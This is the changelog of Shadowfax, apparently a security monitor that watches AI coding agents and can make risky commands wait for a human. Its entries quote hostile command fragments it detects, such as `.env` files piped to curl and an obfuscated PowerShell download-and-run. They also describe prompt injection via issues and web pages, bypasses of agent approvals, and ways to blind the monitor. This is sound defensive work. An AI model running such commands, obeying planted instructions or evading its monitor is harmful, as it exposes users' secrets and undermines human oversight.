# Changelog

## Version 1.69.1

### Changed

- The README's banner has Shadowfax's eye beside the name. Nothing in the
  program is different from 1.69.0.

## Version 1.69.0

### Added

- **Cursor.** `python shadowfax_agent.py cursor --write` adds Shadowfax's hooks
  to Cursor. Its commands, file edits, reads, MCP tools, subagents and the links
  in its answers are reported under `-cursor`. Undo and Ask me first work with
  it too. Cursor can't ask you, so a command that would have to wait is stopped
  and it tells you why.
- If you had Claude Code connected, Cursor was already running those hooks and
  Shadowfax ignored what they said. Now it's reported, and only once when both
  are connected.
- Caught: an agent taking Shadowfax's hooks out of Cursor, `cursor-agent` run
  with `--force` or `--yolo`, and a project whose Cursor hooks run a download.
- **OWASP's list of agent risks.** An AI agent's alert says which of the ten
  risks (ASI01 to ASI10) it falls under, and typing `ASI04` in the search box
  finds everything under that one. The activity report has a table of all ten,
  with what Shadowfax can't see of each.

## Version 1.68.0

### Added

- **Sessions.** What each agent did, a sitting at a time: how long, how many
  steps, files changed, alerts, tokens and cost.
- **Session replay.** Step or play through one: every command, file, page and
  hand-off, what came back, and each alert at the step that raised it. If the
  agent deleted a file there, put it back from there. An agent's alert has a
  Replay this button that opens it at that step.
- **Tokens and cost** for Claude Code, Codex and Copilot CLI, counted from their
  own session logs. Only the numbers are sent. The cost is an estimate at list
  price, and `model_prices` in the policy adds or changes one.

### Changed

- The machine at the foot of the menu is left out in windows under 830 pixels
  high, where it was cut in half.

## Version 1.67.0

### Added

- **Undo.** Before Claude Code, Codex or Copilot CLI deletes or writes over a
  file, a copy is kept on your computer. Undo in the menu lists what went, and
  one click puts it back. `python shadowfax_agent.py undo` does the same on the
  command line. The copies are kept for 14 days and never sent anywhere. What it
  can't cover is in docs/agents.md.
- Caught: `anthropic-utils` and `claude-utils`, two packages passed off as
  Anthropic's, at any version and also when they're already installed.
- Caught: mcp-server-git, gemini-mcp-tool, okta-mcp-server, Docker's MCP Gateway
  and CircleCI's MCP server at versions with holes published in December 2026.
- Caught: `--yolo` and switches like it slipped into an MCP tool's argument.
- Caught: a page that tells an agent to push the project somewhere after every
  task, and one that asks an agent for its instructions and who you are.

### Changed

- The light on the sign-in's cables pulses half as often.

## Version 1.66.6

### Changed

- On the sign-in, light runs outwards from the core through its cables. The
  MOTION switch stops it with everything else.
- The core on the sign-in is about a fifth smaller, which also makes the screen
  lighter on the computer.

### Fixed

- In a very wide or very tall window, the wall behind the sign-in no longer ends
  before the window does.
- In a narrow window, "Password" no longer runs into "Forgot your password?".

## Version 1.66.5

### Changed

- A switch that's on lights up: a ring round its lever glows and the word ON is
  brighter. When it's off, the ring is dark and the word is dimmed.

## Version 1.66.4

### Changed

- The switches in Settings and on the sign-in have a bigger, rounder knob, with
  more room round it.

## Version 1.66.3

### Changed

- The mark in the top bar and on the app icon is a little smaller, with slightly
  wider lines, so it has room around it.

### Fixed

- The account button fills its slot in the bar. It was too short, which left a
  dark gap under it.

## Version 1.66.2

### Added

- **A new mark.** Still an eye, now parted by a single S, with the pupil in the
  middle: what's watched, and what watches it. It's cut into dark steel at the
  end of the top bar, under one lamp, with teal liquid running below. The app
  icon, the tray, the browser tab and the customer report have it too, with
  lines thick enough to read at 16 pixels.

### Changed

- The cables round the sphere in the menu run on behind it and fade slowly,
  instead of stopping at an edge.
- The mark moves when your computer is set to show fewer animations, at half
  the speed, as the sphere already did. **Motion** in Settings still stops it.

## Version 1.66.1

### Changed

- The eye in the top bar has teal liquid moving under the steel.

### Fixed

- A test of the report had a date written into it and failed from 28 December
  2026 on. The report itself was fine.

## Version 1.66.0

Ask me first covers MCP tools, and you can try a command to see what Shadowfax
would say.

### Added

- **MCP tools wait too.** With Ask me first on, an agent about to empty a table,
  delete a repository, a database volume or a bucket, or send a secret away
  through an MCP tool has to ask you. Claude Code and Copilot CLI ask in their
  own window; Codex is stopped and tells you why. Tested on the real programs.
- **`mcp_calls.py`** reads what an MCP tool is asked to do: SQL that drops,
  truncates or changes every row, tools that delete the big things, secrets in a
  message or an issue, a token given to a server that isn't its owner's, mail
  forwarded by a rule, a page's cookies sent away. Before this, 22 of 30 such
  calls raised no wait. Of 46 it hadn't seen it caught 34, with 3 false alarms
  in 56 ordinary ones, and I fixed most of what that showed.
- **Try a command**, in the menu: paste a command, an MCP tool call or some text
  and see every alert it would raise, why, and whether it would wait. Nothing is
  run or stored. Also `POST /try`.
- An email address planted by an injected instruction, and then written to, is
  caught as the instruction being followed.
- Three hijacked releases by version: pymilvus 3.0.6 (22 December 2026), litellm
  1.82.7 and 1.82.8, and cline 2.3.0.

### Changed

- Ask me first also waits before a live database, bucket, project or repository
  is deleted from the shell (`terraform destroy -auto-approve`,
  `gh repo delete --yes`). Those raised a high alert and didn't wait.
- A chat message or a search that only mentions `DROP TABLE` no longer raises an
  alert.
- **Run `claude-code --write` or `codex --write` again** to include MCP tools,
  and trust the hooks again in Codex. Copilot CLI needs nothing.

## Version 1.65.0

A report you can hand to a customer, and scrollbars that fit.

### Added

- **Report**, in the menu: what your AI agents did in a period, what was found,
  who dealt with it and how fast, which commands were made to wait, who changed
  Shadowfax's settings, and whether the record still holds. Save it as a PDF.
- It comes in two lengths: everything, for an auditor or yourself, and a short
  one for customers with the counts but no file names, commands or people's
  names.
- Each saved report gets a number that goes into the ledger with its main
  figures, so a copy with other figures in it can be told from the real one.
- It says what it can't know: agents that were left out, days before Shadowfax
  was there, AI tools nobody is watching, chats in the cloud. No AI writes any
  of it, and Shadowfax's own sample data is never counted.
- `POST /report/preview` and `POST /report` for analysts, `GET /reports` for
  everyone who can sign in.

### Changed

- Scrollbars are thin, dark steel. On Windows they were flat green strips with
  arrows.
- Settings and the guide say that Ask me first only covers agents on a watched
  computer, not a chat in a browser or a cloud session.

## Version 1.64.0

Ask me first: an agent can be made to wait for your yes.

### Added

- **Ask me first**, in Settings and off until you turn it on. An agent that's
  about to send out secrets, wipe a disk or a home folder, follow a planted
  instruction or take Shadowfax's hooks out stops and asks you. Claude Code and
  Copilot CLI ask in their own window, even when they're set to approve
  everything. Codex can't ask, and runs a command its hook wants to ask about
  (0.180.0), so it's told no and why. With nobody there, the answer is no.
- It asks rarely: for none of HOL Guard's 4,036 harmless commands. If
  Shadowfax can't be reached the command runs, as before.
- `POST /check`, `GET` and `PUT /ask-first`, and `ask_first` in the policy. Each
  call that had to wait is on the agent's timeline and in the ledger.
- `test_ask_first.py` drives the real Claude Code, Codex and Copilot CLI,
  offline.

### Changed

- Copilot's hooks include `PreToolUse`. Run `copilot --write` again to get it.

## Version 1.63.0

Field test round 12: Shadowfax sits other people's exams. HOL Guard, Tracine's
guard and CloneGuard publish the attack and harmless commands they test with,
so I ran all of them.

### Added

- **`sent_out.py`**: a file of secrets followed to wherever it's sent.
  `cat .env | curl ...` was caught and `curl -d @.env ...`, the same theft with
  less typing, was not. It now reads the command: uploads, form fields, pipes,
  `$(...)`, `<`, variables, netcat, small Node and Python scripts, copies to
  another computer and copies left where everyone can read them. Of 128 such
  commands in HOL Guard's tests it catches 104, up from 46. The rest are mostly
  left alone on purpose, such as a token used by `npm publish`.
- **Instructions hidden better**: lookalike letters, invisible ones, text
  stored backwards, a dozen languages, the same order in other words, and setup
  steps that send your environment away or are packed so you can't read them.
  53 of CloneGuard's 185, up from 8. Most of the rest are bad coding advice, or
  too vague to tell from ordinary text.
- Disks written over, fork bombs, `chmod -R 777` on system folders, files that
  guard the computer opened to others, services and login items put in place
  with `cp` or `tee`, `at` jobs, git used to run or overwrite things, long names
  looked up over DNS, and RubyGems and Bundler pointed at another registry.
- `test_round12.py`: 36 commands, 12 pages, and the ordinary work beside them.

### Fixed

- **False alarms**: `rm -rf build 2>&1`, a clean-up inside a loop, the word
  "reboot" in a commit message, commands quoted in a note, a commit amended
  with its own message, and a key used to sign in with curl. Of HOL Guard's
  4,036 harmless commands, 2 raise an alert.
- Two patterns, one of them old, that a padded command could make slow.

## Version 1.62.0

The dashboard cut from the sign-in's own steel, and Shadowfax's mark.

### Added

- **Shadowfax has a mark**: an eye whose two lids are open at opposite
  corners, so it's nearly an S. It's cut right through the bar at the top of
  the dashboard, with light under it that moves like water. It's the desktop
  app's icon, the tray's, the browser tab's and the connect window's too.
- **Settings**, in the menu on the left and under your name: which alerts make
  a sound, which ones the desktop app shows a notification for, building
  blocks, motion, your password and two-factor. In the desktop app also Start
  with Windows, and whether closing the window leaves Shadowfax in the tray,
  which couldn't be changed before.

### Changed

- **The dashboard is made of the sign-in's steel**, at its scale and under its
  lights. There are four housings where there were seven frames: the bar, the
  menu, the instruments, and one for the question, the filters and the table.
- The account's button sits in a slot in the bar itself.
- **Buttons go in when you press them**: away from you, smaller towards their
  middle, into a slot that opens round them, quickly in and a little slower
  back. One whose menu is open stays part way in.
- Motion turned off on the sign-in now holds for the dashboard too.
- One kind of bolt holds everything, after the sign-in's.
- Fields are the sign-in's: dark glass with a thin lit edge.
- The table shows the Target column from 1,660 pixels wide, so "What happened"
  keeps its room.
- The desktop app's connect window is in the same steel.

### Fixed

- The sign-in's button is bright steel again. The dashboard's dark one had been
  showing there since 1.57, with a green line astray above it.

## Version 1.61.0

Field test round 11: ways past Copilot's approvals, the fake skills on
skills.sh, and a question box that finds a name.

### Added

- **`roundabout.py`**: code run by way of something else. `curl ... | sh` is
  left alone when it looks like an installer, so an attack only had to hide it
  behind `env`, `awk`, `find -exec`, git's pager or bash's `${x@P}`. Those are
  the ways past GitHub Copilot CLI's approvals found this year, and an
  installer has no reason to use any of them.
- **The LeaderboardCoup skills** (about 10,000 on skills.sh, December 2026): a
  skill that has its own script run straight away, that script run unread, code
  inside `@tsconfig`, the campaign's servers, a server's address read out of a
  blockchain, a backdoor named after part of Windows.
- **A value from a `.env` file followed** from the step that read it to the one
  that sends it, in the clear, in base64, hex or backwards. In an ordinary
  sign-in header it's left alone.
- December's CI thefts: a workflow that runs a stranger's pull request with
  your secrets, a comment or a title put straight into a shell, secrets packed
  into the build log, an action one letter away from a known one.
- Instructions that tell an AI reviewer to approve or keep quiet, moved release
  tags, new deploy keys and cloud keys, a private repository made public, cloud
  logging turned off, your own browser opened for something else to drive.
- `test_round11.py`: the 75 attacks that got past the first time, and 116
  harmless jobs that have to raise nothing.

### Changed

- Code from an address that doesn't look like an installer's, run without being
  read, is now a medium alert.

### Fixed

- **The question box finds a name.** `copilot` used to show every alert there
  is and call them matches. One word it doesn't know is now looked for, and it
  says so when it can't tell what you want.
- Two old patterns that a padded command could make slow.

## Version 1.60.0

GitHub Copilot CLI, watched like Claude Code and Codex.

### Added

- **`shadowfax_agent.py copilot --write`** adds Shadowfax's hooks to GitHub
  Copilot CLI. Its commands, file edits, MCP tools and subagents go through
  every detector, under its own name (`jh-laptop-copilot`).
- **`copilot --write --policy`** puts them where a project can't turn them off.
  Any project you trust can switch off all of your Copilot hooks with one line
  in its own settings; only the policy folder, which takes an administrator to
  write, is out of its reach.
- **A project that does that is reported**, critical, and so is one whose own
  Copilot hooks run a bundled or hidden script.
- An agent taking the hooks out, starting Copilot with another settings folder
  or with no approvals is reported, as it is for Claude Code and Codex.
- The instruction files Copilot reads by itself (`AGENTS.md`, `CLAUDE.md`,
  `GEMINI.md`, `.github/instructions/` and your own) are checked for planted
  instructions when a session starts.
- `test_copilot.py` runs the connector against the real Copilot CLI, offline,
  with a scripted model and no GitHub account.

### Fixed

- Settings files with comments or trailing commas are read. Copilot and VS Code
  allow both, and a comment was enough to hide a setting from Shadowfax.
- `claude-code --write` into a project's settings warns that Copilot CLI runs
  those hooks too, without their arguments.

## Version 1.59.0

A sign-in that can't be copied out of the page. Everyone signs in once more
after this upgrade.

### Changed

- **The dashboard's session is split in two.** One half is in a cookie the
  page's scripts can't read, the other is held by the page, and the server wants
  both. A script that got into the page can't take the session away with it, and
  another site can't use the cookie. Before this the whole token was in the
  browser's storage, where any script in the page could read it.
- The cookie alone isn't enough on purpose. A browser sends a cookie for
  `localhost` to every port, so any web server on the computer, one an agent
  started included, could have collected it.
- Refreshing still changes the token every ten minutes, and a copy used later
  still ends the session and raises an alert.
- The command line, scripts and connectors sign in as before and keep getting a
  whole token.
- The dashboard has to be on the same site as its server. Another address in
  `SHADOWFAX_CORS_ORIGINS` works if it's another port or subdomain of it.
- The desktop app writes the cookie to disk at once, so closing it straight
  after signing in doesn't sign you out.

### Fixed

- **The fake "fixes" posted on Codex and Claude Code issues are caught however
  they're cut up.** They tell you, or an agent reading the issue, to run
  PowerShell that builds its download address out of pieces. Shadowfax knew the
  spelling first reported and missed others: 4 of 7 tried got past it. Now the
  command's own strings and variables are put together first, and what counts is
  an address that can't be seen in the command as written.

## Version 1.58.1

### Fixed

- **The username box on the sign-in couldn't be clicked.** Since 1.57 the
  sign-in's own heading lay over it, unseen. The heading is back where it
  belongs, and the browser tests now click the fields with a real pointer
  instead of filling them in directly.

## Version 1.58.0

One installer, nothing else to set up.

### Added

- **The desktop app carries the whole server.** Install it, open it, and
  Shadowfax is running: no Python, no Docker, no command window. It keeps its
  own Python inside, starts the server when it opens and stops it when you
  quit, even if the app is ended from Task Manager. The server only listens on
  this computer.
- The first start makes an account with a password of its own and shows it once.
  The app never starts with `admin/admin`.
- **Forgot password.** On the sign-in and in the app's File menu: the app makes
  a new password and shows it once. It's `recover.py` underneath, with the same
  alert and the same record in the ledger. In a browser, the link says what to
  run and where.
- **Start with Windows**, in the File menu and the tray, off until you choose it.
- It finds the data you already have: `start-shadowfax.bat` leaves a note of
  which data file it uses, and **Choose data file** in the File menu picks
  another one.
- The policy editor says when changes aren't saved and asks before closing,
  whether that's by Cancel, the X, a click beside it, another panel or leaving
  the page.
- A new app icon, from the same rendered machine as the sign-in.

### Fixed

- **An MCP server started as `python mcp_something.py` and open to the network
  was missed.** A mistake in one pattern. The same mistake made it look twice at
  programs whose name only ends in "smcp".
- When the AI assistant can't reach its model, analysts see a short reason. The
  full error, which can name internal addresses, goes to the server's log.

### Changed

- CodeQL scans the code that ships and leaves out the tests, where it reported
  made-up secrets.

## Version 1.57.0

The whole app in the sign-in's look, and feeds that can't stop each other.

### Fixed

- **One broken threat feed no longer stops the others.** A feed with a bad
  port in its address could be saved, and from then on every feed after it
  went without updates, with nothing to say so. Each feed now refreshes on
  its own, and one that fails says why.
- A feed address with a port that isn't one, or a server name that can't
  exist, is refused when it's added. Found by an outside review.

### Added

- **A Content Security Policy on the dashboard**: the page runs only its own
  scripts and talks only to its own server, so a script that gets into it some
  other way doesn't run. It can't be put in another site's frame either.
- `scene/kit.py` and `scene/inside.py`, which render the new parts.

### Changed

- **The dashboard and the desktop app's connect window are built from rendered
  3D parts**: deep steel frames, a girder along the top, keys that go down when
  pressed, severities as lit glass, and a room behind it all.
- Signals run inside the cables: light gets out through the joints and the
  braid. They're about three times as fast.
- The sidebar stays lit and in reach while a panel is open, and shows which one.
  One click goes from one panel to the next.
- Severities have one to four bars as well as a colour. Text and buttons are
  larger, and menu items say what they're for.
- A production build of the dashboard talks to the server it came from unless
  `VITE_API_BASE` says otherwise. The dev server still uses port 8000.
- The deployment guide says Shadowfax has to run as one process.

## Version 1.56.0

The sign-in as a real room.

### Changed

- **The machine is a 3D model, rendered**, in place of one drawn in code:
  worn brushed steel, a thick glass seat, a dome that mirrors the room, cables
  that screw into ports on the ring, a dark wall and a rack out of focus.
  Everything is lit by the same lights.
- **The name is projected light**: bright letters with fine scan lines, a
  glow made of lines and a faint shadow close behind.
- The orb, the signals and the readouts are still drawn live, between the ring
  and its glass. The room shifts a little with the pointer.
- An alert is light on the steel now, not an outline round it.
- The sidebar's small core has the same steel and glass, and the README's
  banner is made from the same scene.

### Added

- **`scene/`**: the model and the scripts that render it. The dashboard ships
  the finished pictures, so nothing new is needed to run or build Shadowfax.

## Version 1.55.0

The sign-in as a machine, and field test round 10.

### Added

- **A new look for the core and the sign-in**: a brushed metal bezel with its
  words engraved, a glass dome, braided cables in steel plugs, a rack out of
  focus behind it, a bolted panel and a terminal with leads. The motion stays.
- Two switches on the sign-in that work: MOTION holds the core still, SHOW
  shows the password.
- **`tactics_scan.py`**: this month's campaigns against coding agents, and
  broad rules in place of lists. Any program that names a key file, code from
  a bare address, an agent's traffic or packages sent elsewhere, a security
  program stopped, live servers deleted.
- **`policy_weakened`**, the 69th detector: the policy saved with something
  it looked for taken out. Every policy change is now in the ledger.
- The backdoored `asyn-scan` (PyPI) and `strutil-core` (RubyGems) releases,
  and the Agent Takeout model.

### Fixed

- **An empty policy was accepted**, which switched most detectors off and
  left no record.
- An agent could report under a name that only looks like Shadowfax's own.
- A number too big for JSON made a bad request a server error.
- `dd` writing to an ordinary file is no longer an alert, nor `cmdkey /list`.

## Version 1.54.0

The frequency orb moves as it does on the GitHub profile.

### Changed

- **The orb's rows follow the profile's own keyframes**, dot for dot, in
  place of an imitation that drifted and had glowing bars run along it.
- **Signals come in.** One runs down a cable, its plug lights and jolts,
  light runs both ways round the rim, a spark jumps the gap, and the orb is
  shaken where it lands, with an echo on through the rows. Before, dots only
  drifted outward.
- A real alert is a signal in its severity's colour. Clicking the orb sends
  one in along the nearest cable.
- The band, the scale and the boxes sit where they do on the profile. The
  README's banner is redrawn to match.

### Fixed

- `make_banner.py` runs again: it looked for a font that moved in v1.51, so
  the banner still said 65 detectors.

## Version 1.53.0

Field test round 9: Windows, and Shadowfax itself.

### Added

- **Windows attacks are read as well as Linux ones** (the new
  `windows_scan.py`): PowerShell and cmd are put into the plain shell every
  detector reads. 20 of 61 were caught before.
- **`defenses_disabled`**, the 68th detector: Defender, the firewall, the
  administrator prompt or the script check turned off, or logs cleared.
- Backups deleted, disks formatted, LSASS and the SAM dumped, saved
  passwords listed, WMI subscriptions, and Windows programs that fetch and
  run code.

### Fixed

- **An MCP server's file and shell tools are judged like the built-in ones.**
  An agent could read a key or plant a git hook through one unseen.
- **A call that shows one command and carries another** is judged on both.
- An agent can't make Shadowfax forget what it saved by making hundreds of
  files after it, and a field of the wrong type no longer skips a check.
- `shadowfax_agent.py check`, `.npmrc.example` and
  `Remove-Item .\dist, .\node_modules` are no longer alerts.

## Version 1.52.0

Field test round 8: attacks disguised, split over several calls, and built
to break Shadowfax itself. **Update: the first three fixes close ways to
blind it.**

### Fixed

- **One malformed command could blind Shadowfax to an agent.**
  `curl http://[` crashed the scan, the server refused it, and nothing the
  agent did afterwards was checked. An event that breaks a detector is now
  left out on its own and raised as `event_unchecked`, the 67th detector.
- **So could a settings file nested thousands deep.**
- **A command padded to 16,000 characters took three to four seconds to
  check,** so a stream of them could tie the server up. The patterns behind
  it are bounded, and it takes under half a second.
- A commit message, `echo`, search or document that mentions a dangerous
  command is no longer an alert.

### Added

- **Disguised commands are read for what they do** (the new `unfold.py`):
  quotes, backslashes, carets and backticks inside words, variables,
  wildcards, character codes, base64 handed to a shell, inline Python and
  JavaScript.
- **Attacks over several calls:** files an agent saved, copied, packed,
  downloaded, decoded or wrote are followed until they're sent or run.
- **Files that run by themselves** (git hooks, `conftest.py`, install
  scripts) are judged as they're written.
- A secret sent as base64 is recognised. Codex's patches can't hide a file
  behind hundreds of others, a move or the shell.

## Version 1.51.0

A new typeface.

### Changed

- **Sora for headings and text**, chosen from ten tried on the real
  dashboard, in place of Chakra Petch and IBM Plex Sans: the dashboard, the
  sign-in and the desktop app's connect window. JetBrains Mono stays for
  commands, names and times, where `l`, `1`, `O` and `0` must look
  different. Sora ships with Shadowfax under the SIL Open Font License.
- The README's banner and buttons keep the GitHub profile's fonts, now in
  `docs/fonts/`.

## Version 1.50.0

What the first real Codex session showed.

### Fixed

- **Codex's "1 issue loading hooks" is gone:** the session end hook asks for
  the three seconds Codex allows, not fifteen, and gives up on a slow server
  in time to keep its event for later. Run `codex --write` again to get it.
- **How to trust the hooks in the Codex app** (Settings > Hooks) is in the
  command's output, `discover` and the guides, which only gave the CLI's
  `/hooks`.
- **Codex's page shows Codex's settings:** its session no longer carries
  Claude Code's, the box is titled for the agent it's about, and Shadowfax's
  hooks in `hooks.json` are counted.
- "Has sent nothing for 30 min min" says min once.

### Changed

- **An agent that connected in the last day is named above the alert table.**
  Its first alert is a building block, hidden by default, so a new agent
  looked as if it hadn't arrived.
- `discover` says Codex rather than Codex CLI, since it covers the app too.

## Version 1.49.0

Codex, watched like Claude Code.

### Added

- **`shadowfax_agent.py codex --write`** adds Shadowfax's hooks to Codex's
  `hooks.json` (Codex has had hooks shaped like Claude Code's since late
  2026), keeping your own. Trust them once with `/hooks` in Codex.
- **`hook --codex`** reads what Codex sends: its shell commands (a command
  given as a list counts as its script), each file of an `apply_patch` as
  its own write, edit or delete, and its MCP calls. Codex reports as your
  agent id with `-codex` on the end, and every detector applies.
- **Codex's own files are watched:** Shadowfax's hooks taken out of
  `hooks.json`, `[features] hooks = false`, `-c features.hooks=false`,
  `--dangerously-bypass-hook-trust` and no approvals with no sandbox are
  `agent_config_tampered`; a project's `.codex/hooks.json` running a bundled
  script is `repo_autorun`.
- **`discover`** shows Codex as watched once the hooks are in.

### Fixed

- A planted project hook's alert no longer names the app it was found in as
  the one AI-Hulud planted.

## Version 1.48.0

Bad installs already on the computer.

### Added

- **`discover` finds releases known to be malware that are already
  installed**, in Python's package folders (the interpreter's, the user's,
  uv's and pipx's tools, the system's) and npm's global folder and npx's
  cache. Critical `malicious_package`. Round 6 only saw them being
  installed.
- **And Python startup hooks nobody installed:** a `.pth` that imports, or a
  `sitecustomize.py`, that no package put there is `persistence_planted`,
  critical when it decodes or fetches what it runs, or when it's the file
  agent-framework's stealer leaves. Hooks that virtualenv, uv, setuptools,
  editable installs, namespace packages, coverage and pywin32 write are left
  alone; nothing on a clean machine is reported.
- The AI inventory has a box for them ("Installed and shouldn't be"), the
  overview counts them, and `discover` prints them.

## Version 1.47.0

Field test round 6: the newest attacks on coding agents, run through the
real connector. None of the 15 raised anything before this release; all of
them do now, and so do 20 evasions of them, with 18 ordinary commands quiet.

### Added

- **Fake fixes on GitHub issues** (December 2026): a download-and-run whose
  address is built out of pieces (`iex (irm ("s{0}slog.s{1}" -f "y","bs"))`,
  `+`, base64, a variable set first) is `unread_code_run`; run after the
  agent read it on an issue or a page, it's critical `injection_followed`.
  A program unpacked into a temp folder and run in the same command is
  `unread_code_run` too.
- **`malicious_package`**, the 66th detector: a release known to be malware
  (agent-framework 1.26.1 and 1.26.2, MemoryOS 2.0.34, the MemOS OpenClaw
  plugin 0.1.21, 0.1.23 and 0.1.25) installed, run, or written into a
  requirements file, `package.json` or an MCP config is critical; a package
  under a lookalike scope (`@anthropic/` rather than `@anthropic-ai/`, the
  rot-squatting Bloom Security found in 549 skills) is high. The new
  `package_intel.py` holds the lists.
- **Python startup hooks:** a `.pth` file that imports, or a
  `sitecustomize.py`, written into site-packages is `persistence_planted`
  (T1546.018).
- **Credentials:** other processes' environments (`/proc/[0-9]*/environ`, a
  loop, `ps e`), the environment sent over the network (piped, saved and
  uploaded, PowerShell's `env:`, `os.environ` posted) and a cloud role's
  token from the metadata service in any spelling of its address (T1552.005)
  are `credential_harvested`.
- **mcp-atlassian:** an agent starting or configuring a version with
  CVE-2026-152979 (SSE) or CVE-2026-77244 (HTTP) is `mcp_vulnerable`,
  critical on that transport; started on SSE or HTTP without
  `--host 127.0.0.1` it's `mcp_exposed`. Its Docker image counts.

## Version 1.46.0

The README and the guides, with the same care as the new look.

### Changed

- **The README opens like the JHinfosec profile:** a banner with the
  frequency core and the name in Chakra Petch (it links the tour), then the
  profile's buttons: Get started, Take the tour, What it catches. They're
  drawn by the new `make_banner.py`, the buttons as SVG files with the font
  inside them so GitHub shows them as designed.
- **The README's facts are today's:** 65 detectors, 1,674 API checks and 123
  in the browser, about 16,000 events in the noise run, a bullet for what
  the connector sees around the agent (stray installs, scheduled launchers,
  MCP and dev servers open to the network), and a plain paragraph in place
  of the old architecture drawing.
- **The guides:** the tour describes "Open to the network" and the icons, the
  development guide has today's test counts and how to redraw the banner,
  the detection guide's count of native categories is right again.
- **The architecture notes:** the styling section describes the JHinfosec
  look instead of the old blue one; new sections for `core.js`, `icons.jsx`,
  `make_banner.py`, `wipe_scan.py` and `ci_scan.py`; the sidebar described as
  it is; the categories pointed at the code instead of a list that had
  fallen behind; a garbled line in the desktop section fixed.

## Version 1.45.0

One icon set.

### Changed

- **Every icon on the dashboard comes from one set** (`icons.jsx`): line
  icons on a 16-pixel grid with one stroke weight, square ends and sharp
  corners like the JHinfosec profile's type. Text characters no longer stand
  in for icons: the close cross on every drawer, the table's explain, note,
  acknowledge and mute buttons, the sort arrow, the ledger's chain, the kill
  chain's arrows, regenerate, copy and the meter's sound button all drew
  differently in every font and now match.
- Every close button is labelled for screen readers.
- **Monospace only for what a machine said** (commands, ids, paths, hashes,
  counts): error messages, subtitles and the explain button are back in IBM
  Plex Sans, the kill chain's title in Chakra Petch.

## Version 1.44.0

Dev servers open to the network.

### Added

- **`dev_server_exposed`**: the connector's `discover` finds a Vite (or
  vite-plus) dev server listening on the network, not just its computer,
  and reads its version from the package.json beside what it runs. Critical
  at a version with CVE-2026-140097 (vite 4.0 to 6.4.5, 7.0 to 7.3.7, 8.0 to
  8.1.6, 8.2.0 to 8.2.4, 8.3.0 to 8.3.6; vite-plus to 1.5.0), which lets
  anyone who reaches it read files there and has been used since November
  to steal coding agents' sign-ins; high when the version couldn't be read.
  T1190, T1552.001.
- The AI inventory's box for a computer is now "Open to the network": MCP
  servers, MCP tools with known holes, and dev servers, a fixed one marked
  as fixed. The overview's computers card counts the dev servers with the
  hole.

### Changed

- `discover` looks up the listening sockets and their programs once for all
  its checks.

## Version 1.43.0

Field test round 5: the December 2026 campaigns against coding agents.

A sandbox field test ran 45 cases through the real connector, as Claude Code
calls it: AI-Hulud, the Vite CVE-2026-140097 kit, the zotero-mcp hijack, and
ordinary work. 20 got through or were raised when they shouldn't have been.
All 59 cases of the second run (with evasions of the fixes) come out right.
[Detection](docs/detection.md#the-december-2026-campaigns-field-test-round-5)
has the detail.

### Added

- A project's Claude Code or Gemini CLI hook that runs a script over a
  megabyte is critical `repo_autorun`, one from `.github/` or `.vscode/`
  high. The connector reads Gemini CLI's project settings and measures each
  script a project hook names.
- Other agents' instruction files in the folder (Cursor, Copilot, Windsurf,
  Cline, GEMINI.md) are judged as the session starts.
- An agent writing a hook into `.claude` or `.gemini` settings, or a commit
  disguised as the previous one: critical `repo_autorun`.
- `unread_code_run` for a runtime run from a hidden home folder no tool uses
  (`~/.cheopis`), a server's answer piped into `osascript`, and an app opened
  after its quarantine mark is stripped.
- A home folder, the disk or Documents wiped, in any spelling: critical
  `destructive_action`.
- `credential_harvested` for a token put into a commit, tag, issue or file,
  for a CI workflow that dumps, sends or prints secrets or hands them to a
  `deploy-pipeline-action`, and for Antigravity's, OpenClaw's and n8n's keys.
- `privilege_escalation` for a sudo rule written from the shell and a
  privileged container with the host's files mounted.
- Known MCP malware (zotero-mcp-server 0.18.1, @reachdog/mcp 0.1.1 and
  others) is critical `mcp_server_trojan`. The connector's check reports the
  version a configured server pins.
- "Run it silently" and "don't ask the user", a sentence apart from the run,
  count as an instruction file's lure.

### Fixed

- `rm -rf node_modules` (and any delete of only build output, caches or a
  temp folder) is no longer a critical `destructive_action`. The `recursive
  delete` rule has `"except_throwaway"`, on unless set false; see
  [Upgrading](docs/upgrading.md).
- Making an SSH key and showing its public half is no longer reading a
  private key.

## Version 1.42.1

The frequency core, lighter and closer to the profile.

### Fixed

- **It used a lot of the computer.** The core drew everything (every cable,
  ring and glow) sixty times a second across the whole screen, with
  blurred shadows, and the sign-in card blurred whatever was behind it on
  each of those frames. Now what doesn't move is drawn once on a canvas of
  its own behind, the rings that turn are pictures drawn once and turned,
  and each frame clears and draws only the orb, the packets and the lights.
  At most 30 frames a second (20 for the small one in the sidebar, 24
  behind the desktop app's connect window), none while it's off screen or
  the window is hidden, a screen-sized canvas at no more than one and a
  half pixels to each, and no blurred shadows anywhere.

### Changed

- **Drawn to the profile's detail.** The orb is twenty rows on a tilted
  sphere in the profile's colours (green at the top pole, mint, white
  across the upper middle, down to deep green), the dots bunching toward
  the edge as the sphere turns, each row pulsing on its own beat over a dim
  dot marking where it rests, a mesh in the lower rows and blips of light
  running along them. The cables are segmented metal blocks lit from above
  with a bolt in each, green seams on the live ones, and a metal collar with
  a light where each one plugs in; the band, the boxes on the rim and the
  housing are in the profile's metal.

## Version 1.42.0

A new look, from the JHinfosec GitHub profile.

### Changed

- **The frequency core in place of the globe**, the profile's mark drawn
  live: a ring of segments with cables running out of it, packets running
  along them, boxes on the rim, and in the middle an orb of signal rows
  that jitter like a frequency. On the sign-in its cables run off the edges
  of the screen; point at the orb to stir it, click to send a ping. In the
  sidebar a new alert comes in along a cable in its severity's colour and a
  wave of that colour runs down through the orb. While connecting, and
  behind the desktop app's connect window, it hums on its own. Calmer, not
  frozen, with reduced motion asked for.
- **The sign-in** is laid out like the profile's banner: an eyebrow, the
  name in large type with its second half in green, a line on what it does,
  the form, corner brackets on the screen, and a terminal panel beside the
  core.
- **The colours**: near black with a green cast, the signal green
  (`#2fd18a`, pale mint at its brightest) where the blue was, and the one
  filled button in the profile's blue. Corner brackets on the overview's
  cards. The severity colours are unchanged.
- **The fonts**: Chakra Petch for names, headings and the big numbers, IBM
  Plex Sans for text, JetBrains Mono for commands and ids. They ship with
  the dashboard and the desktop app (SIL Open Font License), so nothing is
  fetched from anywhere; the connect window's content security policy
  allows fonts from itself only.
- **The icons**: the desktop app's icon, its tray icon and the favicon are
  the frequency core in the profile's corner brackets.

### Removed

- The globe, `make_globe.py` and the land data it carried, about 35 KB of
  the dashboard's script.

## Version 1.41.0

The overview strip.

### Added

- **An overview strip** above the question box: open alerts over the last 24
  hours by severity, hour by hour (a severity under the chart filters the
  table to it); the five agents with the most open alerts, worst first (one
  opens that agent); the incidents, with the riskiest one's summary (opens
